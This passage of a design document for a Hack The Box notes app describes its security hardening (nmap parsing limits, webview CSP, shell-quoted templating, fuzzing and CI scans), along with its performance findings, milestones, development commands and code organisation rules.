  6. Parse and validate, then show an import preview the user must confirm before anything enters the vault.
  7. Delete the inbox file after a successful import.
  8. The inbox must not contain or sit inside the vault, and can't be a drive root.
- The app **never executes, opens with a shell or previews as HTML** anything from the inbox.

### 6.3 Parsing

- XML via `quick-xml` with **DOCTYPE rejected outright**: no DTDs, no entities, no external resolution. Cap nesting depth and element count.
- Every parsed field is validated: IPs parse as `IpAddr`, ports as `u16`, hostnames must match strict DNS label rules, and banners are stored as inert text.
- Parsers are fuzzed with `cargo fuzz` against nmap XML and text inputs.
- **Output from other tools is not parsed** (§5.17). It's stored as evidence: cleaned of escape and control characters, then fenced. The threat model is unchanged:
  - a fence longer than any backtick run means the output can't end its code block, so it can't add headings, links or markup to the note (property test and the `evidence` fuzz target)
  - it's rendered as code like any pasted output, so stored XSS (risk 3) is no worse than it is today
  - the only values taken out of it are hostnames from DNS-record lines, which pass `validate::hostname` (the same rule as typed hosts) and are added only after you tick them, so a hostile zone can't put a `;` or a space into the `/etc/hosts` command (risk 4)
  - the extractor is small, line-based and has no nesting, and it's covered by a property test and the same fuzz target

### 6.4 Webview / XSS hardening (Tauri v2)

- **Strict CSP:** `default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; form-action 'none'; connect-src ipc: http://ipc.localhost; img-src 'self' data: asset:`. No `unsafe-eval`, no `unsafe-inline` scripts, no remote origins.
  - `style-src` allows `'unsafe-inline'`, because CodeMirror injects its styles at runtime and the Svelte UI uses inline style attributes. Script injection stays blocked.
  - Don't set `frame-src`. Tauri adds the isolation iframe's per-launch origin (`isolation-<uuid>.localhost`) itself, and an explicit `frame-src` blocks it. Found during M0 testing.
- **Markdown rendering:** raw HTML disabled, with the output also passed through DOMPurify as a second layer. No remote images; external images are shown as a placeholder link.
- **Links:** `http(s)` only, opened in the system browser after confirmation, never inside the app. `javascript:`, `file:` and `data:` links are blocked.
- **Untrusted text** (banners, pasted output) is rendered as escaped text or in code blocks only, never interpreted.
- **Tauri capabilities:** least privilege. No `shell` plugin, no generic `fs` plugin exposed to JS. Only the app's own narrow commands are available, each validating its inputs (paths are vault-relative IDs, resolved and checked in Rust).
- Use the Tauri **isolation pattern** so IPC messages pass through a sandboxed validator.
- Devtools disabled in release builds. No remote content is ever loaded.

### 6.5 Safe command templating

- Variables have **types**: `ip`, `hostname`, `port`, `path`, `string`. Values are validated on entry and again on substitution.
- Substitutions are **shell-quoted** by default. Raw insertion requires an explicit `{{!VAR}}` in the playbook author's own YAML.
- Before copying, the app shows a warning badge if the final command contains shell metacharacters that didn't come from the template itself.
- When copying commands and ingesting pastes, strip or flag ANSI/control characters, bidi overrides and zero-width characters.

### 6.6 Data at rest

- Loot is HTB-only data, plaintext by default for simplicity. An optional later setting encrypts `loot.md` values with Windows DPAPI.
- Never store `.ovpn` files or real personal credentials in the vault. The app warns if it detects them.
- The default `.gitignore` excludes `.index/` and `loot.md`. An "export writeup" step strips loot and lets you mark boxes as active or retired, and blocks public export of active ones.
- Recommend keeping the vault out of cloud-sync folders, or encrypting it if it is synced.

### 6.7 Supply chain and build

- Keep dependencies minimal. Commit lockfiles and run `npm ci`.
- Review updates: Dependabot opens weekly PRs for Cargo, npm and GitHub Actions, and CI checks each one.

### 6.7.1 Security testing

| Kind | What runs | Where |
|---|---|---|
| SCA (dependencies) | `cargo deny` with `src-tauri/deny.toml`: advisories, crates.io-only sources, licence allowlist. `npm audit` (moderate and above fail). | CI on every push and weekly |
| SAST (code) | CodeQL (`security-and-quality`) for Rust and TypeScript; clippy with `-D warnings`; a lint test that fails on `{@html}`, `innerHTML`, `eval` and similar sinks | CI |
| Secrets | gitleaks over the whole history (`.gitleaks.toml` allowlists only the fake test fixtures; `.gitleaksignore` pins two false positives by fingerprint) | CI |
| Property tests | Redaction never leaks a loot value or private key; untrusted values render as exactly one shell word; accepted names are safe and resolved paths stay in the vault; parsers of untrusted text never panic; frontmatter round-trips | `cargo test` |
| Fuzzing (in place of DAST) | `cargo-fuzz` targets for nmap output, frontmatter, loot.md, code fences, playbooks and wikilinks, redaction, and tool output stored as evidence | CI: 2 min per target per push, 30 min weekly |
| IPC boundary | The capability grants only the app's commands; isolation and a strict CSP stay on; the isolation hook, actually run, refuses plugin, core and unknown commands | `cargo test`, `npm test` |

- **Why not DAST:** classic DAST scans a running web service, and this app has none. The webview's IPC is only reachable from inside the app. The real attack surface is untrusted content (scan files from the VM, pasted output, notes), so fuzzing and property tests cover it instead.
- **Each property was checked against a deliberately broken implementation** (no quote escaping, `:` allowed in names, fixed-length fences, no loot redaction) to prove it fails when it should.
- **Fuzzing found two real bugs, both in frontmatter round-trips:**
  - List items containing `"` were written as `"a\"b"` but read back as broken lists.
  - The text `'null'` was written back as a plain `null`, which reads as an empty value. CI's fuzz job found this one.
  - Both are fixed, with regression tests and a round-trip property.
- **Refused calls never settle:** a command the isolation hook refuses is dropped before it reaches Rust, so the call never resolves (it doesn't reject either).
- **CodeQL on a private repository:** code scanning uploads need a public repository or GitHub Code Security, so while the repository is private the job keeps the results, prints them and fails on any warning or error. Once it's public, results go to the Security tab.
- **Branch protection:** `.github/rulesets/main.json` protects `main` (no deletion or force-push; changes arrive by pull request with every CI and CodeQL check green; repository admins can bypass). Rulesets need a public repository or GitHub Pro, so apply it when the repository goes public: `gh api -X POST repos/zachbil5/HTB-Notepad/rulesets --input .github/rulesets/main.json`.
- No auto-updater in v1. If one is added later, it must be Tauri's signed updater.
- Sign release builds.

### 6.8 VM hygiene (operational, documented in-app)

Take VM snapshots (Parrot or Kali) before each box, use a host-only network plus the VPN, and keep the VM firewalled from LAN services on the host.

### 6.9 Where it lives in code

| Control | File |
|---|---|
| Path validation, link refusal | `src-tauri/src/vault/path.rs` (tests in `vault/tests.rs`) |
| Atomic writes | `src-tauri/src/vault/atomic.rs` |
| Deleting by moving to `.trash/` (no link following) | `src-tauri/src/vault/trash.rs` |
| Which notes and folders the tree may delete | `src-tauri/src/entries.rs` |
| What one box used (the info panel and the Summary's input) | `src-tauri/src/usage.rs`, with the counting in each module: `playbook/usage.rs`, `loot::tally`, `boxes::tally_timeline` |
| Adding a service by hand (cleaning, refusing duplicates) | `src-tauri/src/services.rs` (`add`); the pick list in `src/lib/core/services.ts` |
| Promoting retrospective lessons (only the box's own, never twice, insert-only) | `src-tauri/src/playbook/promote.rs`, lessons read in `boxes/retro.rs` |
| Recall drills: decks, sessions, the schedule file | `src-tauri/src/drills.rs` and `drills/` |
| The findings lens: the per-box report (findings.md), suggestions, technique mappings | `src-tauri/src/findings.rs` and `findings/` |
| What a box hasn't tried yet (coverage panel) | `src-tauri/src/playbook/coverage.rs` |
| The vault-wide Summary rollup | `src-tauri/src/summary.rs`; the independence metric in `summary/independence.rs` |
| IPC surface | `src-tauri/src/commands/` (one file per feature; shared state and the write lock in `commands/state.rs`) |
| Per-command permissions | `src-tauri/build.rs` + `src-tauri/capabilities/main.json` |
| Isolation hook (command allowlist) | `isolation/index.js` |
| nmap parsing (DOCTYPE refusal, depth and size caps) | `src-tauri/src/scan/xml.rs`, `scan/plain.rs` |
| Scan field cleaning | `src-tauri/src/scan/model.rs` |
| Inbox (no link following, snapshot read) | `src-tauri/src/inbox.rs` |
| Paste and banner cleaning (escape codes, controls, bidi/zero-width) | `src-tauri/src/text.rs` |
| Code fences that pasted output can't break out of | `src-tauri/src/markdown.rs` |
| Other tool output as evidence; hostnames from DNS records | `src-tauri/src/evidence.rs`, `evidence/note.rs`, `evidence/dns.rs` |
| Shell-safe templating | `src-tauri/src/template.rs` |
| Hint ladder gating (unrevealed hints never leave Rust) | `src-tauri/src/playbook/guide.rs`; counts in `playbook/progress.rs` |
| Reference URL allowlist | `src-tauri/src/references.rs` |
| Search index (parameterised SQL, neutralised FTS queries, loot kept out) | `src-tauri/src/index/store.rs`, `index/query.rs` |
| Loot cleaning and flag validation | `src-tauri/src/loot/model.rs` |
| Writeup export (retired-only guard) | `src-tauri/src/export.rs` |
| Writeup redaction and secret warnings | `src-tauri/src/export/redact.rs` |
| CSP | `src-tauri/tauri.conf.json` |

When you add a command, put it in the matching `commands/<feature>.rs` and add it to `main.rs` (as `commands::<feature>::name`), `build.rs`, `capabilities/main.json`, `isolation/index.js` and `src/lib/api/commands.ts`. The `command_lists_agree` test fails if any of them disagree.

## 7. Performance budgets

- Cold start under 500 ms, switching boxes under 50 ms.
  - Measured 2026-11-14 (release build, 1,000-note vault, boot screen off, ms after the process starts; medians of 7 runs):

    | Step | ms |
    |---|---|
    | WebView2 up, page starts loading | ~260 |
    | Bundle loaded, app mounted (frame and empty sidebar painted) | ~305 |
    | Isolation iframe loaded and our hook set | ~340 |
    | Isolation "ready" reaches the page (IPC calls queue until then) | **~1,300** |
    | `open_last_vault` in Rust (index open + sync) | 21 (warm index) / 214 (index rebuilt) |
    | `list_tree` | 6 |
    | Tree painted | **~1,370** |

  - The second away from the app is not encryption or Rust. Tauri's isolation script checks for our hook on a 50 ms `setTimeout` before it posts "ready". The isolation iframe is hidden (`display: none`), so Chromium treats it as a background frame and lines its timers up to 1-second wake-ups. The 50 ms poll fires about 1 s late, in about 90% of launches. `--disable-renderer-backgrounding` and `--disable-backgrounding-occluded-windows` made no difference.
  - **Fix:** the main window sets `additionalBrowserArgs` in `tauri.conf.json` to Tauri's own Windows defaults (`--disable-features=msWebOOUI,msPdfOOUI,msSmartScreenProtection`, which setting the option replaces) plus `--disable-background-timer-throttling`. Measured with nothing attached to the webview, 7 runs each: the vault reaches the frontend at a median of **413 ms** (7 of 7 fast), against 1,385 ms without it (5 of 7 stalled). Isolation stays on. The cost is that the app's timers keep full speed while it's minimised; the inbox poll already stops when the window is hidden, and the rest are short one-off delays.
  - Measuring: `WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS` adds to these arguments rather than replacing them, so a `--remote-debugging-port` run keeps the fix.
  - The marks behind these numbers stay in the code: `startup:*` performance marks (`src/lib/core/startup.ts`, `isolation/index.js`) and Rust timings printed to stderr when `HTB_TIMINGS` is set (`src-tauri/src/startup.rs`).
- FTS search under 50 ms across 1,000+ notes.
- Typing latency under 16 ms. Long lists (timeline, scan output) are virtualized.
  - Notes over 2 MB, or with a block of more than 2,000 lines with no blank line between them (an unfenced tool dump), open as plain text without live preview. The markdown parser is roughly quadratic inside one huge paragraph, and an 8,000-line block cost 363 ms per keystroke.
- The inbox is polled only after an inbox folder has been set.
- Indexing is incremental and runs off the UI thread.
- Effects: a separate layer, toggleable, honours `prefers-reduced-motion`, no idle CPU/GPU use.

## 8. Milestones

- **M0 Skeleton (done):** Tauri v2 + Svelte 5 scaffold, CSP and capabilities locked down from day one, open vault, file tree, CodeMirror live-preview editor, atomic autosave.
- **M1 Box workspace (done):** new-box wizard (Ctrl+Shift+B), box header with copyable IP, hosts, `/etc/hosts` line and variables, typed and validated variables, phase and milestone tracker that logs automatically, timeline quick-log (Ctrl+L) with paste sanitizing.
- **M2 Enumeration engine (done):** nmap import (paste, or the shared-folder inbox; XML, normal and grepable), service notes with tabs in the box header, question-style starter playbooks with reference links, step progress and "found" logging, saving your own commands into playbooks, safe templating, Parrot/Kali profiles. Shortcuts: Ctrl+I import, Ctrl+G toggle the guide panel.
- **M3 Knowledge (done):** masked loot view backed by markdown tables, wikilink follow/create/autocomplete, backlinks panel, SQLite FTS5 search, Ctrl+K palette.
- **M4 Learning loop (done):** auto-filled retrospective on the Retro phase, Progress view with technique usage (since replaced by the Summary view), redacted retired-only writeup export.
- **M5 Fun (done):** flag-capture decrypt/glitch, PWNED stamp, skippable boot screen, four themes and optional scanlines, settings dialog (Ctrl+,), respects reduced motion unless you opt in.
- **M6 Learning layer (in progress):** graduated hints in playbook steps with counted reveals (done, §5.6); the independence metric in the Summary (done, §5.7); the per-box coverage panel (done, §5.8). Tier 1 complete. Retrospective lessons into playbooks (done, §5.10). Recall drills (done, §5.11). The findings lens (done, §5.12). Refinements: Welcome and sidebar (§5.13), logging findings (§5.14), calmer screens (§5.15), getting started and streaks (§5.16).
- **Tool output as evidence:** other tools' output (paste or inbox) filed as inert evidence against the box or a service note, with suggested hostnames from dig output (§5.17).

## 9. Development

Requirements: Node 24+, Rust stable (MSVC), and WebView2, which ships with Windows 11.

| Task | Command |
|---|---|
| Install dependencies | `npm ci` |
| Run with hot reload | `npm run tauri dev` |
| Type-check the frontend | `npm run check` |
| Rust tests and lints | `cargo test` / `cargo clippy --all-targets` (in `src-tauri/`) |
| Frontend security tests | `npm test` |
| Rust dependency policy | `cargo deny check` (in `src-tauri/`; install with `cargo install cargo-deny`) |
| Fuzz a parser | `cargo +nightly fuzz run scan` (in `src-tauri/`; targets: `scan`, `frontmatter`, `loot`, `fences`, `playbook`, `redact`, `evidence`) |
| Release build and installer | `npm run tauri build` |

Notes:
- The Rust crate is a library (`src/lib.rs`, with `run()`) plus a thin `main.rs`, the standard Tauri v2 layout. The fuzz targets and tests link against the library.
- Fuzzing needs nightly Rust and `cargo install cargo-fuzz`. On Windows, add the MSVC AddressSanitizer runtime folder (`...\VC\Tools\MSVC\<version>\bin\Hostx64\x64`) to `PATH`, or run it in CI on Linux.
- TypeScript is pinned to 6.x because `svelte-check` doesn't support TypeScript 7 yet.
- The frontend's choice lists (phases, OS, difficulty, profiles, log kinds) live in `src/lib/core/schema.ts`, vault paths in `core/paths.ts`, and UI timings in `core/timings.ts`. The `schema_matches_frontend` test fails if schema.ts or paths.ts drift from the Rust enums and constants.
- Difficulty colours are theme tokens (`--diff-easy` and so on in `app.css`).
- Shared button classes (`.primary`, `.secondary`, `.ghost`) and shared basics (`.muted`, `.error`, `code`, `kbd`, `textarea`, `.dialog-footer`) live in `app.css`. Components add only their own tweaks.
- When one component's parts share styles (for example the loot sections), the parent keeps them, scoped with `.parent :global(...)`, so the parts don't copy them.
- Frontend layout (`src/lib/`, imported as `$lib/...` across folders and `./...` within one):

  | Folder | Holds | May import |
  |---|---|---|
  | `api/` | `types.ts` (mirrors the Rust structs), `commands.ts` (typed calls), `errors.ts` | `core/` |
  | `core/` | `schema.ts`, `paths.ts`, `timings.ts`: constants shared with Rust | nothing |
  | `util/` | `clipboard.ts`, `copier.svelte.ts`, `tree.ts` | `api/`, `core/` |
  | `state/` | the state classes, plus `storage.ts` (per-computer UI flags) | `api/`, `core/`, `util/` |
  | `components/` | `app/` (sidebar, status bar, palette, `summary/`, shortcuts), `box/` (header, forms, playbook, `loot/`, `import/`), `editor/` (CodeMirror setup), `fx/` (effects and their settings), `common/` (`Modal`, `ConfirmDelete`, `Icon`) | everything above |

  - `App.svelte` sits on top and lays the window out.
  - Types that state classes need (`Dialog`, `Note`, `SaveStatus`, `BoxFormValues`) are defined in `state/`, so state never imports from components.
  - App state lives in `src/lib/state/` as classes with `$state` fields:
    - `ui`: dialogs, status messages, side panel
    - `workspace`: vault, tree, open note, saving, following links
    - `box`, `guide`, `loot`, `backlinks`, `inbox`: one class each
  - Each state class owns the `$effect`s that reload it when what it depends on changes. Classes hear about editor saves through `workspace.onSaved`. They're created in `App.svelte`, which ties those effects to its lifetime.
  - `App.svelte` is layout and wiring only: it creates the state objects and connects the few flows that span several of them (shortcuts, palette, "found" opening the quick log).
  - The effects layer is `components/fx/Effects.svelte`.
  - Copy buttons use `createCopier()` from `util/copier.svelte.ts`.
- Contract tests between Rust and the UI (all run by `cargo test`):
  - `command_lists_agree`: the five IPC command lists.
  - `schema_matches_frontend`: `core/schema.ts` and `core/paths.ts`.
  - `api_types_match_rust_json`: every response type's JSON fields equal its interface in `api/types.ts`, built from real calls on a temporary vault.
- `npm audit` reports 2 low-severity advisories in `deepmerge`, pulled in by `@sveltejs/vite-plugin-svelte`. It's build-time only, nothing in the shipped app uses it, and there's no fix upstream yet. Re-check on upgrades.

## 10. Code organization

The aim is a repo you can read one file at a time: each file has one clear job, every rule lives in one place, and the code follows the conventions Svelte 5 is built around. New code follows these rules, and existing code is brought in line in phases (§10.9).

### 10.1 One job per file

- A file's name says what it does, and it opens with a one-line comment stating its purpose and what it doesn't own.
- A file over about 300 lines of code (tests not counted) is a sign it does more than one job: split it.

### 10.2 One home for every rule

- Each piece of logic lives in exactly one module, and everything else imports it.
- Copy-paste is allowed once: the second time something is needed, it moves into a shared module.
- Rules shared between Rust and the UI (choice lists, paths, IPC commands, response types) are kept in step by contract tests (§9), not by care.

### 10.3 Layers, with dependencies pointing one way

- **Rust:**
  - pure core (parsing, validation, rendering; no file access)
  - → vault storage (the only code that touches files)
  - → features (boxes, playbooks, scans, loot, export)
  - → `commands/` (the IPC layer)
- **UI:**
  - `api/` (typed calls to Rust)
  - → `state/` (shared reactive state)
  - → components
  - → `App.svelte` (puts it together)
- Lower layers never import higher ones.

### 10.4 Group by feature

When a feature grows past one file it becomes a folder of focused files (for example `boxes/model.rs`, `boxes/store.rs`, `boxes/timeline.rs`; `components/box/…`), not a folder of "all the parsers" or "all the helpers".

### 10.5 Thin edges

- IPC commands only check input, call one feature function and convert errors. Business logic never lives in a command.
- Components only show state and report what the user did through callback props. The work happens in state modules and in Rust.

### 10.6 Svelte 5 conventions

- Runes only: `$state`, `$derived`, `$props`, `$bindable`. No stores or `createEventDispatcher` in new code.
- `$derived` for anything computed. `$effect` only to sync with the outside world (loading from Rust, timers, DOM APIs), with `untrack` where a dependency must not re-trigger it.
- Shared state lives in `.svelte.ts` modules (classes with `$state` fields) instead of being passed down through layers of props.
- Components take props in and report out through callback props (`onsave`, `onopen`). Composition uses snippets.
- Styling:
  - colours and sizes are variables in `app.css`, so themes work everywhere
  - shared classes (buttons, badges, form rows) live in `app.css`
  - components keep only the scoped styles that are theirs

### 10.7 Tests

- Tests sit next to the code they test (`#[cfg(test)] mod tests`), moving to a sibling `tests.rs` when long.
- Pure core functions are tested without a vault; features are tested on a temporary vault.
- Boundaries between Rust and the UI have contract tests.

### 10.8 Comments

Comments explain why, not what. Security-relevant choices name the DESIGN section that motivates them (for example "DESIGN §6.5").

### 10.9 Bringing the current code in line

Each phase is one commit, verified by the tests, the type check and an in-app smoke run.

1. **Principles** (this section). Done.
2. **Rust shared helpers.** Done:
   - `markdown.rs` holds code fences, headings and fence writing, which used to be repeated in `index.rs`, `export.rs`, `playbook.rs` and `boxes.rs`.
   - Using one fence rule fixed a bug. The index and export used to toggle on any ```` ``` ```` line, so a ```` ``` ```` inside a longer fence (how pasted output is stored) ended the block early: headings in pasted output were demoted on export, and `[[links]]` inside code were indexed. Regression tests cover both.
   - `text.rs` holds cleaning and capitalizing, which used to be in `boxes.rs`, `scan.rs`, `loot.rs`, `vault.rs` and `export.rs`.
   - `clock.rs` holds timestamps and durations.
   - `Frontmatter::scalar`, `text` and `list` replace the getter copies in `boxes.rs`, `services.rs` and `playbook.rs`.
3. **Rust feature folders.** Done:
   - `boxes/`, `playbook/`, `scan/`, `vault/`, `index/`, `loot/` and `commands/` are folders of focused files.
   - Each `x.rs` is a short facade: module docs, the list of parts, and the public API it re-exports. Callers outside a feature don't change, and helpers internal to a feature are `pub(super)`.
   - Redaction is in `export/redact.rs`.
   - Everything the app ships and writes into vaults (first-run layout, starter playbooks, profiles and templates, built-in fallbacks) is in `starter.rs`.
   - Tests moved with their code. The existing tests, unchanged, check that behavior stayed the same.
   - No Rust file has more than about 230 lines of code. `frontmatter.rs` (about 300) stays whole: a parser and its writer are one job.
4. **UI state modules.** Done:
   - `src/lib/state/` has `ui`, `workspace`, `box`, `guide`, `loot`, `backlinks` and `inbox`.
   - `App.svelte` went from 790 to 384 lines, about 100 of them styles; its script is now about 110 lines of construction and wiring.
   - The guide reloads when the box changes, instead of being reloaded by hand after each box update.
5. **Component splits and shared UI classes.** Done:
   - `BoxHeader` is now the title row plus `BoxChips`, `PhaseStepper` and `BoxTabs`.
   - `PlaybookPanel` lists the steps, and `PlaybookStep` is one expanded step. It only exists while open, so an unsaved command edit is dropped on collapse without extra code.
   - `LootPanel` holds the four section components in `box/loot/`, which share masking helpers from `reveal.svelte.ts`.
   - `ImportScan` holds the paste tab and the import flow; `box/import/` has `InboxSetup`, `InboxFiles` and `ScanPreviewTable`.
   - The repeated text, code, kbd, textarea and dialog-footer styles moved into `app.css`.
   - No box component is over about 230 lines.
6. **Folder layout.** Done:
   - `src/lib/` is now `api/`, `core/`, `util/`, `state/` and `components/{app,box,editor,fx,common}/`.
   - `api.ts` is split into `types.ts`, `commands.ts` and `errors.ts`, with an `index.ts` so `$lib/api` still imports everything.
   - Files moved with `git mv`, so their history follows them.
   - Imports use `$lib/...` across folders and `./...` within one; the alias is set in `vite.config.ts` and `tsconfig.json`.
   - Three types moved down into `state/`, so the layers in §10.3 hold everywhere: state no longer imports from components.

All six phases are done.
